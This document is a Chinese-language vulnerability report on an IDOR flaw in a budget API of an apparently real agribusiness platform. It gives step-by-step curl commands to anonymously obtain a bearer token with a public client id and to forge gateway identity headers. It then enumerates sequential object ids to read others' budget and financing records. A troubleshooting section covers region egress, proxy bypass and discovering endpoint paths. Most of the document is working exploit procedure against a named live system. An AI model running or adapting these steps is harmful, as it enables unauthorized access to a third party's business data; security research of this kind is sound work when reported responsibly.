# coreagro-orcamento BFF 预算对象 IDOR（匿名 + 网关身份头越过）

## 结论
预算模块 BFF 只有"消费方身份"校验（LEGO 网关的 identidade/intencao 头 + 一个 role 为空的
client_credentials token），没有对象级属主校验。整数 id 可顺序遍历，返回他人真实预算对象。

## 环境与前提
- 入口：`https://<agro-host>/coreagro-orcamento/bff/v1/orcamentos/{id}`
- token 端点：`https://<wso2-idp>/oauth2/token`，`client_id` 公开在门户 `environment.json`，**无需 secret**
- 出口：目标所在区域（本例 BR）。非本区域访问 token 端点会吃 AkamaiGHost 403
- 零账号 / 零 Cookie / 零用户 token；请求间隔 ≥3s

## 步骤 1：匿名取 0-role Bearer
```bash
TOKEN=$(curl -sS --noproxy '*' -X POST 'https://<wso2-idp>/oauth2/token' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'grant_type=client_credentials&client_id=<public-client-id>' \
  | python3 -c 'import sys,json;print(json.load(sys.stdin)["access_token"])')
echo ${#TOKEN}   # 实测 943
```
回显：`{"access_token":"eyJ4NXQiOiJaalJt...","token_type":"Bearer","expires_in":3600}`

## 步骤 2：单对象读取（关键请求包）
```
GET /coreagro-orcamento/bff/v1/orcamentos/1000 HTTP/1.1
Host: <agro-host>
Authorization: Bearer <943 字符 token>
identidade: consumidor_teste
intencao: teste
```
回显（HTTP 200, 466B）：
```json
{"id":1000,"valorTotal":17733.99,"valorRecursosProprios":0,"valorFinanciado":17733.99,
 "percentualAstec":1.5,"valorAstec":266.01,"astecFinanciada":true,"produtividade":3900,
 "valorVenda":2,"rbe":35100,"valorTotalFinanciado":18000,"receitaLiquida":17100,
 "unidadeMedida":{"id":14,"nome":"TONELADA(S)"}}
```

## 步骤 3：顺序遍历（IDOR 证据）
同 token 同头，id=1/2/3/4/5/100/500/1000/5000 全部 **200**，
valorTotal 分别为 `1.33 / 10 / 10 / 10 / 10 / 150000 / 200000.01 / 17733.99 / 63800` BRL。
逐 id 无 404、无 403、无属主校验 → 任意编号对象均可读。

## 步骤 4：阴性对照
- 仅 `Authorization`（去掉 identidade + intencao）→ **401** `{"title":"Consumidor nao autorizado","status":401}`
- 仅 `identidade` 不带 `intencao` → 同样 **401**
→ 证明 200 来自网关身份头成对放行，而不是该接口匿名公开。

## 影响边界
对象字段为预算/融资业务数据（金额、产量、RBE、净收入、计量单位），
**未包含 CPF/姓名等客户身份字段**，故影响限于预算数据越权读取，不含客户 PII。

## 失败模式
1. `401 Consumidor nao autorizado`：头缺失、拼写错，或 identidade/intencao 值不被当前网关接受
   （从门户前端 JS / environment.json 抄最新值，常为 `consumidor_teste` / `teste`）。
2. token 端点 403 + `AkamaiGHost`：出口区域不对。
3. 假 200：本机代理污染，必须 `--noproxy '*'` / `requests.trust_env=False`。
4. 端点 404：确认 `/<app>/bff/v1/` 前缀，可先读 `/<app>/bff/v3/api-docs` 摸真实路径。